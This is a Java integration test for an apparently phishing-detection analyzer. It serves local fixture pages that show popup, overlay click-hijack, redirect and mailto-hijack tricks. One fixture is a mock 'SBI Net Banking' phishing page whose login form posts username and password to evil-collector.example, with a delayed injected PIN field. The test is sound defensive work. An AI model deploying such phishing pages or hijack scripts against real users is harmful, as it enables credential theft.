package com.phishguard.analyzer;

import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.SerializationFeature;
import com.phishguard.entity.*;
import com.phishguard.repository.*;
import com.phishguard.service.PdfReportService;
import com.phishguard.service.RiskScoringEngine;
import com.phishguard.service.impl.RiskScoringEngineImpl;
import com.sun.net.httpserver.HttpServer;
import java.io.IOException;
import java.io.OutputStream;
import java.lang.reflect.Proxy;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Instant;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.springframework.test.util.ReflectionTestUtils;

import static org.junit.jupiter.api.Assertions.*;

class PlaywrightDynamicIntegrationTest {

    private static HttpServer server;
    private static int port;

    @BeforeAll
    static void startServer() throws IOException {
        server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        port = server.getAddress().getPort();

        server.createContext("/target", ex -> respondHtml(ex, 200, "<html><head><title>Landing Target</title></head><body><h1>Landed</h1></body></html>"));

        // (a) Popup on first click
        server.createContext("/popup-on-click", ex -> respondHtml(ex, 200, """
            <html><head><title>Popup Test</title></head>
            <body style="margin:0;height:100vh;">
              <div id="content">Click anywhere</div>
              <script>
                document.addEventListener('click', function() {
                  window.open('/target', '_blank');
                }, { once: true });
              </script>
            </body></html>
            """));

        // (b) Transparent full-page overlay link
        server.createContext("/overlay-hijack", ex -> respondHtml(ex, 200, """
            <html><head><title>Overlay Test</title></head>
            <body style="margin:0;height:100vh;">
              <h1>Normal Article</h1>
              <a href="/target" style="position:fixed;inset:0;width:100vw;height:100vh;z-index:9999;opacity:0;display:block;"></a>
            </body></html>
            """));

        // (c) JS location redirect after click
        server.createContext("/js-redirect-on-click", ex -> respondHtml(ex, 200, """
            <html><head><title>JS Click Redirect</title></head>
            <body style="margin:0;height:100vh;">
              <div>Click body to redirect</div>
              <script>
                document.addEventListener('click', function() {
                  window.location.assign('/target');
                }, { once: true });
              </script>
            </body></html>
            """));

        // (d) HTTP 302 redirect
        server.createContext("/http-302", ex -> {
            ex.getResponseHeaders().add("Location", "http://127.0.0.1:" + port + "/target");
            ex.sendResponseHeaders(302, -1);
            ex.close();
        });

        // (e) Meta refresh redirect
        server.createContext("/meta-refresh", ex -> respondHtml(ex, 200, """
            <html><head>
              <meta http-equiv="refresh" content="0;url=/target">
              <title>Meta Refresh</title>
            </head><body>Redirecting...</body></html>
            """));

        // (f) Non-anchor global click handler triggering mailto: protocol + (g) document.addEventListener
        server.createContext("/protocol-hijack", ex -> respondHtml(ex, 200, """
            <html><head><title>Protocol Hijack</title></head>
            <body style="margin:0;height:100vh;">
              <h1>Click anywhere on this heading</h1>
              <script>
                document.addEventListener('click', function() {
                  window.open('mailto:hijack@evil.example', '_blank');
                }, { once: true });
              </script>
            </body></html>
            """));

        // (h) Declared anchor mailto: link (benign contact link)
        server.createContext("/declared-mailto", ex -> respondHtml(ex, 200, """
            <html><head><title>Contact Us</title></head>
            <body style="margin:0;height:100vh;">
              <a id="contact" href="mailto:contact@example.com">Email Support</a>
            </body></html>
            """));

        // (i) Local phishing demo fixture: external password form, brand impersonation ("SBI Net Banking"),
        //     2s-delayed dynamically injected password form, and click-triggered popup.
        server.createContext("/phish-sbi", ex -> respondHtml(ex, 200, """
            <html><head><title>SBI Net Banking - Verify Account</title></head>
            <body style="margin:0;padding:24px;height:100vh;font-family:sans-serif;">
              <h1>SBI Net Banking</h1>
              <p>Urgent: verify your account to avoid suspension.</p>
              <form action="http://evil-collector.example/collect" method="post">
                <input type="text" name="user" placeholder="Username" />
                <input type="password" name="pass" placeholder="Password" />
                <button type="submit">Sign In</button>
              </form>
              <script>
                setTimeout(function() {
                  var f = document.createElement('form');
                  var p = document.createElement('input');
                  p.type = 'password';
                  p.name = 'pin';
                  f.appendChild(p);
                  document.body.appendChild(f);
                }, 2000);
                document.addEventListener('click', function() {
                  window.open('/target', '_blank');
                }, { once: true });
              </script>
            </body></html>
            """));

        server.start();
    }

    @AfterAll
    static void stopServer() {
        if (server != null) {
            server.stop(0);
        }
    }

    private static void respondHtml(com.sun.net.httpserver.HttpExchange ex, int status, String html) throws IOException {
        byte[] bytes = html.getBytes(StandardCharsets.UTF_8);
        ex.getResponseHeaders().add("Content-Type", "text/html; charset=UTF-8");
        ex.sendResponseHeaders(status, bytes.length);
        try (OutputStream os = ex.getResponseBody()) {
            os.write(bytes);
        }
    }

    private PlaywrightBehaviorAnalyzer createTestAnalyzer() {
        PlaywrightBehaviorAnalyzer analyzer = new PlaywrightBehaviorAnalyzer();
        ReflectionTestUtils.setField(analyzer, "enabled", true);
        ReflectionTestUtils.setField(analyzer, "blockPrivateIps", false); // Test-only for localhost test server
        ReflectionTestUtils.setField(analyzer, "timeoutMs", 6000);
        ReflectionTestUtils.setField(analyzer, "globalBudgetMs", 35000L);
        return analyzer;
    }

    @Test
    void detectsPopupOnFirstClickWithClickTrigger() {
        var res = createTestAnalyzer().analyzeDynamic("http://127.0.0.1:" + port + "/popup-on-click");
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, res.status());
        assertTrue(res.popupCount() >= 1, "Expected popupCount >= 1");
        assertTrue(res.evidenceEvents().stream().anyMatch(e ->
            ("POPUP".equals(e.type()) || "UNEXPECTED_POPUP".equals(e.type()))
                && ("CLICK".equals(e.trigger()) || "TAP".equals(e.trigger()))),
            "Expected POPUP/UNEXPECTED_POPUP evidence with CLICK or TAP trigger");
    }

    @Test
    void detectsTransparentFullPageOverlay() {
        var res = createTestAnalyzer().analyzeDynamic("http://127.0.0.1:" + port + "/overlay-hijack");
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, res.status());
        assertTrue(res.clickHijackOverlayDetected(), "Expected clickHijackOverlayDetected");
        assertTrue(res.evidenceEvents().stream().anyMatch(e -> "CLICK_HIJACK_OVERLAY".equals(e.type())));
    }

    @Test
    void detectsJsLocationRedirectAfterClick() {
        var res = createTestAnalyzer().analyzeDynamic("http://127.0.0.1:" + port + "/js-redirect-on-click");
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, res.status());
        assertTrue(res.finalUrl().endsWith("/target"), "Expected finalUrl to end with /target, got: " + res.finalUrl());
        assertTrue(res.evidenceEvents().stream().anyMatch(e ->
            ("JS_NAVIGATION".equals(e.type()) || "UNEXPECTED_REDIRECT".equals(e.type()) || "SAME_DOMAIN_NAVIGATION".equals(e.type()))
                && ("CLICK".equals(e.trigger()) || "TAP".equals(e.trigger()))));
    }

    @Test
    void detectsHttp302Redirect() {
        var res = createTestAnalyzer().analyzeDynamic("http://127.0.0.1:" + port + "/http-302");
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, res.status());
        assertTrue(res.finalUrl().endsWith("/target"));
        assertTrue(res.evidenceEvents().stream().anyMatch(e -> "HTTP_3XX".equals(e.type()) && Integer.valueOf(302).equals(e.statusCode())));
    }

    @Test
    void detectsMetaRefreshRedirect() {
        var res = createTestAnalyzer().analyzeDynamic("http://127.0.0.1:" + port + "/meta-refresh");
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, res.status());
        assertTrue(res.finalUrl().endsWith("/target") || res.evidenceEvents().stream().anyMatch(e -> "META_REFRESH".equals(e.type())));
    }

    @Test
    void detectsGlobalClickHandlerAndExternalProtocolTrigger() {
        var res = createTestAnalyzer().analyzeDynamic("http://127.0.0.1:" + port + "/protocol-hijack");
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, res.status());
        assertTrue(res.evidenceEvents().stream().anyMatch(e -> "GLOBAL_CLICK_HANDLER".equals(e.type())),
            "Expected GLOBAL_CLICK_HANDLER evidence");
        assertTrue(res.evidenceEvents().stream().anyMatch(e -> "EXTERNAL_PROTOCOL_HANDLER_TRIGGER".equals(e.type())
                && e.toUrl() != null && e.toUrl().startsWith("mailto:")),
            "Expected EXTERNAL_PROTOCOL_HANDLER_TRIGGER for mailto:");
    }

    @Test
    void nonAnchorMailtoIsStrongWhileDeclaredAnchorMailtoIsInfo() {
        PlaywrightBehaviorAnalyzer analyzer = createTestAnalyzer();
        RiskScoringEngineImpl engine = new RiskScoringEngineImpl();

        var hijackRes = analyzer.analyzeDynamic("http://127.0.0.1:" + port + "/protocol-hijack");
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, hijackRes.status());
        boolean hijackTriggered = hijackRes.evidenceEvents().stream()
            .anyMatch(e -> "EXTERNAL_PROTOCOL_HANDLER_TRIGGER".equals(e.type()));
        assertTrue(hijackTriggered, "Non-anchor mailto: click must emit EXTERNAL_PROTOCOL_HANDLER_TRIGGER");

        var hijackRisk = engine.evaluateRisk(
            0, 10, false, true, false, false, List.of(), true, List.of(),
            new RiskScoringEngine.RedirectAndContentSignals(
                0, 0, false, false, 0, false, 0, 0, 0, false, false, false, 0, false, false, false, true, false, 0)
        );
        assertTrue(hijackRisk.evidenceItems().stream()
            .anyMatch(e -> "EXTERNAL_PROTOCOL_HANDLER_TRIGGER".equals(e.category()) && "STRONG".equals(e.tier()) && e.scoreContribution() > 0));

        var declaredRes = analyzer.analyzeDynamic("http://127.0.0.1:" + port + "/declared-mailto");
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, declaredRes.status());
        assertFalse(declaredRes.evidenceEvents().stream()
            .anyMatch(e -> "EXTERNAL_PROTOCOL_HANDLER_TRIGGER".equals(e.type())),
            "Declared <a href='mailto:...'> click must NOT emit EXTERNAL_PROTOCOL_HANDLER_TRIGGER");

        var declaredRisk = engine.evaluateRisk(
            0, 10, false, true, false, false, List.of(), true, List.of(),
            new RiskScoringEngine.RedirectAndContentSignals(
                0, 0, false, false, 0, false, 0, 0, 0, false, false, false, 0, false, false, false, false, false, 1)
        );
        assertTrue(declaredRisk.evidenceItems().stream().allMatch(e -> "INFO".equals(e.tier()) && e.scoreContribution() == 0));
        assertEquals(0, declaredRisk.finalScore());
    }

    @Test
    void phishingDemoFixtureProducesScoreBreakdownAndExportsSample() throws Exception {
        PlaywrightBehaviorAnalyzer analyzer = createTestAnalyzer();
        String url = "http://127.0.0.1:" + port + "/phish-sbi";
        var dyn = analyzer.analyzeDynamic(url);
        assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, dyn.status());
        assertTrue(dyn.popupCount() >= 1, "Expected click-triggered popup");
        assertTrue(dyn.jsInjectedFormDetected(), "Expected 2s-delayed injected password form");

        RiskScoringEngineImpl engine = new RiskScoringEngineImpl();
        var signals = new RiskScoringEngine.RedirectAndContentSignals(
            dyn.redirectCount(),
            0,
            dyn.redirectLoopDetected(),
            false,
            1,
            true, // "SBI Net Banking" on non-SBI host
            dyn.popupCount(),
            dyn.hiddenIframeCount(),
            dyn.downloadAttemptCount(),
            dyn.jsInjectedFormDetected(),
            dyn.clickHijackOverlayDetected(),
            false,
            dyn.thirdPartyDomainCount(),
            true,
            false,
            true,
            false,
            dyn.evidenceEvents().stream().anyMatch(e -> "GLOBAL_CLICK_HANDLER".equals(e.type())),
            0
        );
        var risk = engine.evaluateRisk(
            25, 85, false, false, true, true,
            List.of("Brand mismatch: page references SBI on non-SBI host", "CRITICAL: Password form submits to evil-collector.example"),
            true, List.of(), signals
        );
        int sum = risk.evidenceItems().stream().mapToInt(RiskScoringEngine.EvidenceRecord::scoreContribution).sum();
        assertEquals(Math.min(100, sum), risk.finalScore());
        assertEquals(RiskScoringEngine.RiskCategory.CRITICAL_RISK, risk.category());

        Scan scan = new Scan("WEBSITE", url, risk.finalScore(), risk.category().name());
        scan.setId(999L);
        scan.setCreatedAt(Instant.now());
        ScanResult scanResult = new ScanResult(scan, "PHISHING", 85.0, risk.ruleScore(), risk.verdict(),
            String.join(" | ", risk.securityRecommendations()));

        List<ScanEvidence> evEntities = risk.evidenceItems().stream()
            .map(e -> new ScanEvidence(scan, e.category(), e.tier(), e.description(), e.severity(),
                e.timestampMs(), e.trigger(), e.clickedElement(), e.declaredHref(), e.actualDestination(),
                e.scriptSource(), e.scoreContribution()))
            .toList();

        DomainAnalysis domain = new DomainAnalysis();
        domain.setScan(scan);
        domain.setDomainName("127.0.0.1");
        domain.setIpAddress("127.0.0.1");
        domain.setSslValid(false);
        domain.setSslIssuer("None (HTTP)");
        domain.setRedirectCount(dyn.redirectCount());

        WebsiteSnapshot snapshot = new WebsiteSnapshot();
        snapshot.setId(999L);
        snapshot.setScan(scan);
        snapshot.setCanonicalUrl(url);
        snapshot.setVersionNumber(1);
        snapshot.setPageTitle(dyn.dynamicTitle());
        snapshot.setFormCount(2);
        snapshot.setPasswordFieldCount(2);
        snapshot.setDynamicAnalysisStatus(dyn.status().name());
        snapshot.setScreenshotPath(dyn.screenshotPath());

        PdfReportService pdfService = new PdfReportService(
            repoProxy(ScanRepository.class, (m, a) -> "findById".equals(m) ? Optional.of(scan) : null),
            repoProxy(ScanResultRepository.class, (m, a) -> "findByScanId".equals(m) ? Optional.of(scanResult) : Optional.empty()),
            repoProxy(DetectedIndicatorRepository.class, (m, a) -> List.of()),
            repoProxy(DomainAnalysisRepository.class, (m, a) -> "findByScanId".equals(m) ? Optional.of(domain) : Optional.empty()),
            repoProxy(WebsiteSnapshotRepository.class, (m, a) -> "findByScanId".equals(m) ? Optional.of(snapshot) : Optional.empty()),
            repoProxy(WebsiteChangeEventRepository.class, (m, a) -> List.of()),
            repoProxy(ScanEvidenceRepository.class, (m, a) -> "findByScanIdOrderByIdAsc".equals(m) ? evEntities : List.of())
        );

        byte[] pdfBytes = pdfService.generateSecurityReport(999L);
        assertTrue(pdfBytes.length > 2000);
        Path samplesDir = Path.of("..", "docs", "samples");
        Files.createDirectories(samplesDir);
        Files.write(samplesDir.resolve("phishing_demo_report.pdf"), pdfBytes);

        ObjectMapper mapper = new ObjectMapper().enable(SerializationFeature.INDENT_OUTPUT);
        Map<String, Object> jsonPayload = Map.of(
            "note", "Generated from local phishing fixture (test-only blockPrivateIps=false; live port 8080 blocks 127.0.0.1 via SSRF guard)",
            "scannedUrl", url,
            "riskScore", risk.finalScore(),
            "riskCategory", risk.category().name(),
            "verdict", risk.verdict(),
            "evidenceSum", sum,
            "evidenceItems", risk.evidenceItems(),
            "dynamicEvents", dyn.evidenceEvents()
        );
        Files.writeString(samplesDir.resolve("phishing_demo_report.json"), mapper.writeValueAsString(jsonPayload));
    }

    @SuppressWarnings("unchecked")
    private <T> T repoProxy(Class<T> iface, java.util.function.BiFunction<String, Object[], Object> handler) {
        return (T) Proxy.newProxyInstance(
            iface.getClassLoader(),
            new Class<?>[]{iface},
            (proxy, method, args) -> handler.apply(method.getName(), args)
        );
    }

    @Test
    void twentyConsecutiveLocalPopupScansDoNotLeakChromiumProcesses() {
        long before = ProcessHandle.allProcesses()
            .filter(p -> p.info().command().map(c -> c.toLowerCase().contains("chrome")).orElse(false))
            .count();

        PlaywrightBehaviorAnalyzer analyzer = createTestAnalyzer();
        ReflectionTestUtils.setField(analyzer, "globalBudgetMs", 12000L);
        for (int i = 0; i < 20; i++) {
            var res = analyzer.analyzeDynamic("http://127.0.0.1:" + port + "/popup-on-click");
            assertEquals(PlaywrightBehaviorAnalyzer.DynamicStatus.COMPLETED, res.status());
        }

        long after = ProcessHandle.allProcesses()
            .filter(p -> p.info().command().map(c -> c.toLowerCase().contains("chrome")).orElse(false))
            .count();
        System.out.println("LOCAL_POPUP_20_SCAN_LEAK_CHECK: before=" + before + " after=" + after);
        assertTrue(after <= before, "Chromium processes leaked after 20 scans: before=" + before + ", after=" + after);
    }
}
